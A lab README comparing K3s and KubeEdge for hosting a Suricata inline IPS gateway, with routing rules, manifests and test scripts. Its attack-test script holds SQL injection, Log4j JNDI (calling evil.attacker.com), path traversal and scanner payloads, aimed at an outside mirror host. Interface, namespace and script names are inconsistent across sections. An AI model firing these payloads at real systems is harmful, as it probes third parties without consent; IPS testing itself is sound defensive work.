# Cloud-Native SD-Branch / Transparent Security Gateway Lab
## Comparative Study: K3s vs. KubeEdge on Debian 12 (3-VM Topology)

---

## 1. Executive Summary & Lab Purpose

This project implements a **Cloud-Native Software-Defined Branch (SD-Branch) / Transparent Inline Security Gateway**. Rather than protecting a single co-located web server, the `edge-node` functions as an **in-line network router and perimeter firewall/IPS** scrubbing transit traffic passing between the local branch LAN (`ens224`) and the WAN/Internet (`ens192`).

The edge gateway workload is orchestrated container-natively and evaluated sequentially across two paradigms:
1. **Phase 1: K3s Worker Node** (Kubernetes control-plane with `k3s-agent`).
2. **Phase 2: KubeEdge EdgeCore Node** (Cloud-edge split federation with offline SQLite autonomy and QUIC/WebSocket tunnel).

### Core Research Questions
* **Control-Plane Overhead:** What is the background WAN chatter and idle resource footprint (RAM/CPU) of `k3s-agent` vs `edgecore` on a gateway node?
* **In-Line Transit Line-Rate Scrubbing:** Can a containerized Suricata IPS attached to the Linux Netfilter `FORWARD` chain (NFQUEUE) inspect and filter transit traffic without introducing unacceptable packet latency?
* **Partition Tolerance & Offline Survivability:** When the WAN control link to the cloud is severed (simulating cloud outage), does the edge gateway continue routing and defending branch transit traffic autonomously, or does Kubernetes evict/freeze the gateway pod?
* **State Reconciliation:** When the cloud link recovers, how smoothly does the edge node re-sync telemetry and rule state without dropping active client connections?

---

## 2. VM Topology & Network Architecture

```
                          +-------------------------------------------------+
                          |             VM 1: edge-controller              |
                          |  IP: 10.91.128.38 (VM-NAT / WAN)                |
                          |  - K3s Server API (:6443)                       |
                          |  - KubeEdge CloudCore (:10000, :10002)          |
                          |  - EK Stack: Elasticsearch (:9200/:30920)       |
                          |  - Kibana Dashboard (:5601/:30561)                |
                          +-------------------------------------------------+
                                                  ▲
                                                  │ WAN Uplink (VM-NAT)
                                                  │ Control Plane & Telemetry Only
                                                  ▼
                          +-------------------------------------------------+
                          |               VM 2: edge-node                   |
                          |            (Transparent Gateway)                |
                          |  NIC 1 (ens192 / WAN): 10.91.128.39 (VM-NAT)    |
                          |  NIC 2 (ens224 / LAN): 10.0.0.1/24 (vSwitch)    |
                          |  - Linux IP Forwarding + NAT Masquerade         |
                          |  - iptables FORWARD -> NFQUEUE 0                |
                          |  - Pod: Suricata IPS (L3-L7 DPI) + Telemetry    |
                          +-------------------------------------------------+
                                                  ▲
                                                  │ Branch LAN (Isolated vSwitch)
                                                  │ Default Gateway: 10.0.0.1
                                                  ▼
                          +-------------------------------------------------+
                          |              VM 3: edge-client                  |
                          |                (Branch Host)                    |
                          |  NIC 1 (ens192 / WAN): 10.91.128.41 (Mgmt SSH)  |
                          |  NIC 2 (ens224 / LAN): 10.0.0.100/24 (vSwitch)  |
                          |  - All outbound test traffic routed via 10.0.0.1|
                          |  - Benign Traffic (Web, DNS, Ping)              |
                          |  - Malicious Attacks (Exploits, Scans, C2)      |
                          +-------------------------------------------------+
```

### IP & Routing Matrix

| VM Hostname | Interface | Network | IP Address | Gateway / Route | Purpose |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **`edge-controller`** | `ens192` | VM-NAT | `10.91.128.38/24` | `10.91.128.1` | Cloud control plane & central telemetry collector |
| **`edge-node`** | `ens192` | VM-NAT | `10.91.128.39/24` | `10.91.128.1` (Default) | Outbound WAN transit & Cloud tunnel |
| | `ens224` | Isolated vSwitch | `10.0.0.1/24` (Static) | None (Local Direct) | LAN Gateway IP for branch clients |
| **`edge-client`** | `ens192` | VM-NAT | `10.91.128.41/24` | `10.91.128.0/24 dev ens192` | Dedicated interface for Management / SSH from Bastion |
| | `ens224` | Isolated vSwitch | `10.0.0.100/24` (Static) | `default via 10.0.0.1 dev ens224` | All outbound transit traffic forced through `edge-node` |

---

## 3. How the Transparent In-Line Gateway Operates

### Data Plane (Transit Traffic):
1. `edge-client` sends an outbound packet to an external server (e.g. `curl http://kebo.pens.ac.id/debian`).
2. The packet hits `edge-node` on `ens224`.
3. The Linux kernel evaluates the `FORWARD` table:
   ```bash
   iptables -I FORWARD -i ens224 -o ens192 -j NFQUEUE --queue-num 0
   iptables -I FORWARD -i ens192 -o ens224 -m conntrack --ctstate ESTABLISHED,RELATED -j NFQUEUE --queue-num 0
   ```
4. **Suricata IPS Container** (running inside K3s/KubeEdge Pod with `NET_ADMIN` and `hostNetwork: true`):
   - Reads packets off queue 0.
   - Performs protocol decoding (IP, TCP, UDP, ICMP, DNS, HTTP, TLS).
   - Evaluates signature rule sets.
   - **Decision:**
     - **Benign Traffic:** Issues `NF_ACCEPT`. The Linux kernel NATs the packet (`POSTROUTING MASQUERADE`) and forwards it out `ens192` to the destination.
     - **Malicious Payload:** Issues `NF_DROP`. The packet is dropped immediately on the wire. Suricata writes an alert to `/var/log/suricata/eve.json`.
5. **Telemetry Sidecar:**
   - Reads `eve.json` and streams compact alert notifications over the WAN link to `edge-controller:9200 / :30920 (Elasticsearch) & :5601 (Kibana)`.

> **CRITICAL ROUTING RULE FOR `edge-client`**:  
> To guarantee all benchmark and attack traffic hits the `edge-node` through the isolated LAN vSwitch (and not looped through VM-NAT), traffic destined for `10.0.0.1` must explicitly egress via `eth1`. Verify on `edge-client`:
> ```bash
> ip route get 10.0.0.1
> # Must output: 10.0.0.1 dev eth1 src 10.0.0.100
> ```

---

## 3. Base OS Preparation (Run on All 3 Debian 12 VMs)

Execute the following setup on clean Debian 12 installations:

```bash
# 1. Update system packages
sudo apt update && sudo apt upgrade -y
sudo apt install -y curl wget git jq iptables ipset socat conntrack net-tools tcpdump

# 2. Disable Swap permanently (Mandatory for Kubernetes & KubeEdge)
sudo swapoff -a
sudo sed -i '/ swap / s/^\(.*\)$/#\1/g' /etc/fstab

# 3. Load required kernel modules
sudo tee /etc/modules-load.d/edge-lab.conf <<EOF
overlay
br_netfilter
iptable_filter
nfnetlink_queue
EOF

sudo modprobe overlay
sudo modprobe br_netfilter
sudo modprobe iptable_filter
sudo modprobe nfnetlink_queue

# 4. Configure Kernel Sysctl parameters
sudo tee /etc/sysctl.d/99-edge-lab.conf <<EOF
net.bridge.bridge-nf-call-iptables  = 1
net.ipv4.ip_forward                 = 1
net.bridge.bridge-nf-call-ip6tables = 1
net.netfilter.nf_conntrack_max      = 131072
EOF

sudo sysctl --system
```

### Static IP Setup for Isolated vSwitch (LAN)

#### On `edge-node`:
Edit `/etc/network/interfaces` or systemd-networkd for `eth1`:
```ini
auto eth1
iface eth1 inet static
    address 10.0.0.1
    netmask 255.255.255.0
```
Bring interface up: `sudo ifup eth1` or `sudo ip addr add 10.0.0.1/24 dev eth1 && sudo ip link set eth1 up`

#### On `edge-client`:
Edit `/etc/network/interfaces` or systemd-networkd for `eth1`:
```ini
auto eth1
iface eth1 inet static
    address 10.0.0.100
    netmask 255.255.255.0
```
Bring interface up: `sudo ifup eth1` or `sudo ip addr add 10.0.0.100/24 dev eth1 && sudo ip link set eth1 up`

Verify connectivity between client and edge:
```bash
# From edge-client:
ping -c 3 10.0.0.1
```

---

## 4. Container Runtime Setup on `edge-node`

KubeEdge and K3s both interface cleanly with standard `containerd`:

```bash
# On edge-node:
sudo apt install -y containerd

# Generate clean config with systemd cgroup
sudo mkdir -p /etc/containerd
containerd config default | sudo tee /etc/containerd/config.toml
sudo sed -i 's/SystemdCgroup = false/SystemdCgroup = true/' /etc/containerd/config.toml

sudo systemctl restart containerd
sudo systemctl enable containerd
```

---

## 5. Workload Architecture: The In-Line Security Scrubber

The workload running on `edge-node` is a coordinated multi-container Pod deployed with `hostNetwork: true`.

```
                    [ Incoming LAN Traffic on eth1: 10.0.0.1 ]
                                       │
                                       ▼
               [ Linux iptables: Intercept Port 80 via NFQUEUE 0 ]
                                       │
                                       ▼
    ┌─────────────────────────────────────────────────────────────────────┐
    │ Pod: `edge-security-scrubber` (Namespace: `edge-security`)          │
    │                                                                     │
    │  [ Container 1: Suricata IPS (L3/L4) ]                              │
    │  - Attached to NFQUEUE 0                                            │
    │  - Inspects TCP flags, port scan anomalies, malicious packet shapes │
    │  - Drops attacks instantly via NF_DROP                              │
    │  - Passes clean packets via NF_ACCEPT                               │
    │  - Writes alerts to shared emptyDir: `/var/log/suricata/eve.json`   │
    │                                                                     │
    │                                  │ Clean Packets                    │
    │                                  │ NF_ACCEPT (Clean Transit)        │
    │                                  ▼                                  │
    │  [ Netfilter POSTROUTING ]                                          │
    │  - iptables -t nat -A POSTROUTING -o ens192 -j MASQUERADE           │
    │  - Forwards clean branch traffic out to WAN / Internet              │
    │                                                                     │
    │  [ Container 2: Filebeat Sidecar (v8.17.4 Suricata Module) ]        │
    │  - Tails `/var/log/suricata/eve.json` (`alert`, `drop`, `http`, `dns`)│
    │  - Ships NDJSON directly to Elasticsearch (`:9200` / `:30920`)      │
    │  - Enriched via ES Ingest Pipeline -> Kibana Dashboards (`:5601`)   │
    └─────────────────────────────────────────────────────────────────────┘
```

---

## 6. Execution Phase 1: Deploying on K3s

### Step 1.1: Initialize K3s Server on `edge-controller`
```bash
# On edge-controller (<IP_CONTROLLER>):
curl -sfL https://get.k3s.io | sh -s - \
  --disable traefik \
  --disable servicelb \
  --node-ip=<IP_CONTROLLER>

# Capture join token
NODE_TOKEN=$(sudo cat /var/lib/rancher/k3s/server/node-token)
echo "K3s Join Token: ${NODE_TOKEN}"
```

### Step 1.2: Join `edge-node` as a K3s Worker
```bash
# On edge-node (<IP_EDGE_NODE>):
curl -sfL https://get.k3s.io | K3S_URL=https://<IP_CONTROLLER>:6443 \
  K3S_TOKEN="${NODE_TOKEN}" \
  sh -s - agent \
  --node-ip=<IP_EDGE_NODE>

# Set edge node label on edge-controller:
kubectl label node edge-node node-role.kubernetes.io/edge=true --overwrite
```

### Step 1.3: Deploy EK Stack & Scrubber Workload
Deploy Elasticsearch + Kibana (`helm/ek-stack`) and the scrubber (`helm/edge-scrubber` or `manifests/01..03`):
```bash
# Recommended via Helm:
helm upgrade --install ek-stack ./helm/ek-stack --namespace logging --create-namespace
helm upgrade --install edge-scrubber ./helm/edge-scrubber --namespace edge-security --create-namespace \
  --set network.wanInterface=<NIC_WAN> --set network.lanInterface=<NIC_LAN>

# Or manually (Suricata IPS only):
kubectl apply -f manifests/01-namespace.yaml
kubectl apply -f manifests/02-suricata-config.yaml
kubectl apply -f manifests/03-scrubber-daemonset.yaml
```

### Step 1.4: Run Benchmark & Exploit Suite
From `edge-client`, execute the test scripts targeting an external HTTP endpoint (`http://kebo.pens.ac.id/`) routed through `edge-node` (`10.0.0.1`):
```bash
./scripts/run_benchmark.sh
CONTROLLER_IP=<IP_CONTROLLER> ./scripts/run_attacks.sh
```
Record:
* Latency (`p50`/`p90`/`p99`) & requests/sec under `wrk` load (`30` connections, `20s`).
* 100% block rate on SQLi, Log4j JNDI, Path Traversal, and `sqlmap` scanner.
* Memory footprint of `k3s-agent`, `suricata`, and `filebeat` on `edge-node`.

### Step 1.5: WAN Partition Test (`chaos_wan_test.sh`)
Simulate a WAN control-plane failure on `edge-node`:
```bash
CONTROLLER_IP=<IP_CONTROLLER> ./scripts/chaos_wan_test.sh
```
* `edge-node` transitions to `NotReady` after `node-monitor-grace-period` (40s).
* Verify benign transit (`curl -I http://kebo.pens.ac.id/`) and in-line exploit blocking continue uninterrupted.

---

## 7. Clean Reset Procedure (K3s $\to$ Fresh KubeEdge Control Plane)

To ensure an unbiased Phase 2 benchmark without residual `k3s-agent` processes, CNI rules, or incompatible Kubernetes API versions (`KubeEdge v1.18.0` requires `K8s v1.29`):

```bash
# 1. On edge-node: uninstall k3s-agent & flush CNI/iptables
sudo /usr/local/bin/k3s-agent-uninstall.sh || true
sudo iptables -F && sudo iptables -t nat -F && sudo iptables -t mangle -F && sudo iptables -X
sudo rm -rf /etc/cni/net.d/* /var/lib/cni/*

# 2. On edge-controller: reinstall K3s pinned to v1.29.15+k3s1 (for KubeEdge v1.18.0)
sudo /usr/local/bin/k3s-uninstall.sh || true
curl -sfL https://get.k3s.io | INSTALL_K3S_VERSION=v1.29.15+k3s1 sh -s - \
  --disable traefik --disable servicelb --node-ip=<IP_CONTROLLER>
```
*(Or via Ansible: `ansible-playbook -i ansible/inventory.ini ansible/clean-k3s.yml` followed by `ansible/04-kubeedge.yml`.)*

---

## 8. Execution Phase 2: Deploying on KubeEdge (`v1.18.0`)

### Step 2.1: Initialize KubeEdge CloudCore on `edge-controller`
```bash
# On edge-controller:
curl -fsSL https://github.com/kubeedge/kubeedge/releases/download/v1.18.0/keadm-v1.18.0-linux-amd64.tar.gz | tar -xz -C /tmp
sudo mv /tmp/keadm-v1.18.0-linux-amd64/keadm/keadm /usr/local/bin/keadm
sudo chmod +x /usr/local/bin/keadm

sudo keadm init --advertise-address=<IP_CONTROLLER> \
  --kubeedge-version=v1.18.0 \
  --kube-config=/etc/rancher/k3s/k3s.yaml

KE_TOKEN=$(sudo keadm gettoken --kube-config=/etc/rancher/k3s/k3s.yaml)
```

### Step 2.2: Install `containerd`, CNI Plugins & Join `edge-node`
```bash
# On edge-node:
sudo apt-get update && sudo apt-get install -y containerd
sudo mkdir -p /etc/containerd /opt/cni/bin /etc/cni/net.d
containerd config default | sed "s/SystemdCgroup = false/SystemdCgroup = true/g" | sudo tee /etc/containerd/config.toml >/dev/null
sudo systemctl enable --now containerd && sudo systemctl restart containerd

curl -fsSL https://github.com/containernetworking/plugins/releases/download/v1.6.2/cni-plugins-linux-amd64-v1.6.2.tgz | sudo tar -xz -C /opt/cni/bin
cat <<EOF | sudo tee /etc/cni/net.d/10-containerd-net.conflist
{"cniVersion":"1.0.0","name":"containerd-net","plugins":[{"type":"bridge","bridge":"cni0","isGateway":true,"ipMasq":true,"ipam":{"type":"host-local","ranges":[[{"subnet":"10.88.0.0/16"}]],"routes":[{"dst":"0.0.0.0/0"}]}}]}
EOF

curl -fsSL https://github.com/kubeedge/kubeedge/releases/download/v1.18.0/keadm-v1.18.0-linux-amd64.tar.gz | tar -xz -C /tmp
sudo mv /tmp/keadm-v1.18.0-linux-amd64/keadm/keadm /usr/local/bin/keadm
sudo chmod +x /usr/local/bin/keadm

sudo keadm join \
  --cloudcore-ipport=<IP_CONTROLLER>:10000 \
  --token="${KE_TOKEN}" \
  --kubeedge-version=v1.18.0 \
  --cgroupdriver=systemd \
  --edgenode-name=edge-node \
  --remote-runtime-endpoint=unix:///run/containerd/containerd.sock
```

Verify on `edge-controller`:
```bash
kubectl wait --for=condition=Ready node/edge-node --timeout=120s
kubectl label node edge-node node-role.kubernetes.io/edge=true --overwrite
kubectl get nodes -o wide
```

### Step 2.3: Deploy KubeEdge-Compatible Workload (`Pod` without `subPath`)
Because KubeEdge `edged` does not support ConfigMap `subPath` mounts or K3s Cluster DNS, deploy using Helm `mode=kubeedge` (or `manifests/04-scrubber-pod.yaml`):
```bash
helm upgrade --install edge-scrubber ./helm/edge-scrubber \
  --namespace edge-security --create-namespace \
  --set mode=kubeedge \
  --set network.wanInterface=<NIC_WAN> \
  --set network.lanInterface=<NIC_LAN> \
  --set filebeat.elasticsearchHost=http://<IP_CONTROLLER>:30920
```

### Step 2.4: Repeat Benchmark & WAN Partition Test
Run `./scripts/run_benchmark.sh`, `./scripts/run_attacks.sh`, and `./scripts/chaos_wan_test.sh` identically and compare `edgecore` RAM, `iptables` cleanliness, throughput, and offline survivability.

---

## 9. Workload Manifest Specifications

### Directory Layout
```
edge-scrubber-lab/
├── ansible/
│   ├── inventory.ini
│   ├── 01-base-network.yml
│   ├── 02-k3s-siem.yml
│   ├── 03-ek-stack.yml
│   ├── 04-kubeedge.yml
│   ├── clean-k3s.yml
│   └── clean-kubeedge.yml
├── helm/
│   ├── ek-stack/
│   └── edge-scrubber/
├── manifests/
│   ├── 01-namespace.yaml
│   ├── 02-suricata-config.yaml
│   ├── 03-scrubber-daemonset.yaml
│   └── 04-scrubber-pod.yaml
└── scripts/
    ├── run_benchmark.sh
    ├── run_attacks.sh
    ├── chaos_wan_test.sh
    └── clean_to_kubeedge.sh
```

### Manifest: `manifests/04-scrubber-daemonset.yaml`
```yaml
apiVersion: apps/v1
kind: DaemonSet
metadata:
  name: edge-security-scrubber
  namespace: edge-system
spec:
  selector:
    matchLabels:
      app: edge-scrubber
  template:
    metadata:
      labels:
        app: edge-scrubber
    spec:
      hostNetwork: true
      dnsPolicy: ClusterFirstWithHostNet
      nodeSelector:
        node-role.kubernetes.io/edge: "true"
      initContainers:
        # Enable Linux IP Forwarding, NAT Masquerade on WAN, and NFQUEUE on FORWARD chain
        - name: setup-transit-routing
          image: alpine:latest
          securityContext:
            capabilities:
              add: ["NET_ADMIN"]
          command:
            - /bin/sh
            - -c
            - |
              sysctl -w net.ipv4.ip_forward=1
              # NAT masquerade so branch clients can route to WAN
              iptables -t nat -D POSTROUTING -o ens192 -j MASQUERADE 2>/dev/null || true
              iptables -t nat -A POSTROUTING -o ens192 -j MASQUERADE
              # Intercept all transit traffic between LAN (ens224) and WAN (ens192) via NFQUEUE 0
              iptables -D FORWARD -i ens224 -j NFQUEUE --queue-num 0 2>/dev/null || true
              iptables -I FORWARD -i ens224 -j NFQUEUE --queue-num 0
              iptables -D FORWARD -o ens224 -m conntrack --ctstate ESTABLISHED,RELATED -j NFQUEUE --queue-num 0 2>/dev/null || true
              iptables -I FORWARD -o ens224 -m conntrack --ctstate ESTABLISHED,RELATED -j NFQUEUE --queue-num 0
              echo "NFQUEUE 0 enabled on FORWARD chain for transit traffic."
      containers:
        # 1. Suricata IPS (L3-L7 Transparent In-Line Deep Packet Inspection)
        - name: suricata-ips
          image: jasonish/suricata:latest
          securityContext:
            capabilities:
              add: ["NET_ADMIN", "NET_RAW", "SYS_NICE"]
          command:
            - suricata
            - -q
            - "0"
            - -c
            - /etc/suricata/suricata.yaml
          volumeMounts:
            - name: suricata-config
              mountPath: /etc/suricata
            - name: shared-logs
              mountPath: /var/log/suricata

        # 2. Telemetry Log Forwarder (Sidecar)
        - name: filebeat
          image: curlimages/curl:latest
          command:
            - /bin/sh
            - -c
            - |
              touch /var/log/suricata/eve.json
              tail -F /var/log/suricata/eve.json | while read -r line; do
                if echo "$line" | grep -q '"event_type":"alert"'; then
                  curl -s -X POST -H "Content-Type: application/json" -d "$line" http://<IP_CONTROLLER>:9200 || true
                fi
              done
          volumeMounts:
            - name: shared-logs
              mountPath: /var/log/suricata
      volumes:
        - name: shared-logs
          emptyDir: {}
        - name: suricata-config
          configMap:
            name: suricata-ips-config
```

---

## 10. Benchmarking & Attack Test Suite (Run on `edge-client`)

First, ensure `edge-client` routes outbound transit traffic through the edge gateway:
```bash
# Add route for target destinations via 10.0.0.1 (or set default gateway)
sudo ip route add 10.91.128.0/24 dev ens192  # Retain SSH management
sudo ip route replace default via 10.0.0.1 dev ens224
```

### Script: `scripts/benchmark-clean.sh` (Transit Throughput & Latency)
```bash
#!/bin/bash
# Benign HTTP load test across transparent gateway to external mirror
TARGET="http://kebo.pens.ac.id/"

echo "=========================================="
echo "  BENIGN TRAFFIC LOAD TEST (wrk)"
echo "=========================================="
wrk -t4 -c50 -d30s --latency "${TARGET}"
```

### Script: `scripts/attack-suite.sh` (In-Line Threat Drops)
```bash
#!/bin/bash
TARGET="http://kebo.pens.ac.id"

echo "[*] 1. Testing SQL Injection Transit Drop (Suricata IPS)..."
# In-line drop causes connection to hang or reset immediately:
curl --connect-timeout 3 -m 5 -s "${TARGET}/?id=1%20UNION%20SELECT%201,version(),user()--" || echo " -> [BLOCKED BY EDGE IPS]"

echo "[*] 2. Testing Log4j / RCE Signature Drop..."
curl --connect-timeout 3 -m 5 -s -H "User-Agent: \${jndi:ldap://evil.attacker.com/x}" "${TARGET}/" || echo " -> [BLOCKED BY EDGE IPS]"

echo "[*] 3. Testing Path Traversal Signature..."
curl --connect-timeout 3 -m 5 -s "${TARGET}/../../../../etc/passwd" || echo " -> [BLOCKED BY EDGE IPS]"

echo "[*] 4. Testing Malicious Scanner User-Agent..."
curl --connect-timeout 3 -m 5 -s -A "sqlmap/1.5#dev" "${TARGET}/" || echo " -> [BLOCKED BY EDGE IPS]"

echo "[*] 5. Testing Transit Port Scan..."
nmap -sS -p 80,443,8080,22 <IP_TARGET>
```

---

## 11. Comparative Evaluation Metrics Sheet

Record these metrics across both phases:

| Evaluation Metric | K3s Worker Node | KubeEdge EdgeCore Node | Notes / Significance |
| :--- | :--- | :--- | :--- |
| **Idle Agent Memory (RAM)** | *___ MB* | *___ MB* | Memory available for security buffers |
| **Idle Background WAN Traffic** | *___ KB/hr* | *___ KB/hr* | Control plane chatter over WAN |
| **Clean Request Latency (p99)** | *___ ms* | *___ ms* | In-line inspection latency added |
| **Clean Throughput (Req/sec)** | *___ req/s* | *___ req/s* | Line-rate capacity |
| **Exploit Block Rate** | *___ %* | *___ %* | Target 100% (SQLi, XSS, Scans) |
| **WAN Partition Behavior** | Evicted / Survived? | Evicted / Survived? | 15-minute WAN disconnect test |
| **WAN Reconnect Burst (pps)** | *___ pkts/s* | *___ pkts/s* | Network sync storm on reconnect |

---

## 12. Next Implementation Steps

1. Verify static IP and routing on `edge-node` (`eth1: 10.0.0.1`) and `edge-client` (`eth1: 10.0.0.100`).
2. Run Phase 1 on K3s and collect the baseline benchmark numbers.
3. Run `ansible/clean-k3s.yml` and bootstrap Phase 2 with `ansible/04-kubeedge.yml`.
4. Compare the results against the evaluation matrix.


---

## Automation & Telemetry Architecture Update (Ansible + Helm + EK Stack)

* **Infrastructure Provisioning (`ansible/`):** Platform-agnostic playbooks (`01-base-network.yml`, `02-k3s-siem.yml`, `03-ek-stack.yml`, `04-kubeedge.yml`, `clean-k3s.yml`, `clean-kubeedge.yml`) configure dual-NIC routing, kernel modules (`overlay`, `br_netfilter`, `nfnetlink_queue`), sysctl tuning (`ip_forward`, `vm.max_map_count`), and K3s control/worker nodes.
* **Workload Packaging (`helm/edge-scrubber/`, `helm/ek-stack/`):**
  * `helm/ek-stack` deploys single-node **Elasticsearch `8.17.4`** + **Kibana `8.17.4`** (no Logstash, saving ~569 MiB RAM) plus a `filebeat-suricata-setup` Job that loads official Suricata ECS ingest pipelines and `[Filebeat Suricata]` Kibana dashboards.
  * `helm/edge-scrubber` deploys Suricata IPS (`NFQUEUE 0`) alongside a **Filebeat `8.17.4`** (`suricata` module) sidecar streaming `eve.json` directly to Elasticsearch (`:9200` in K3s, or NodePort `:30920` in KubeEdge).
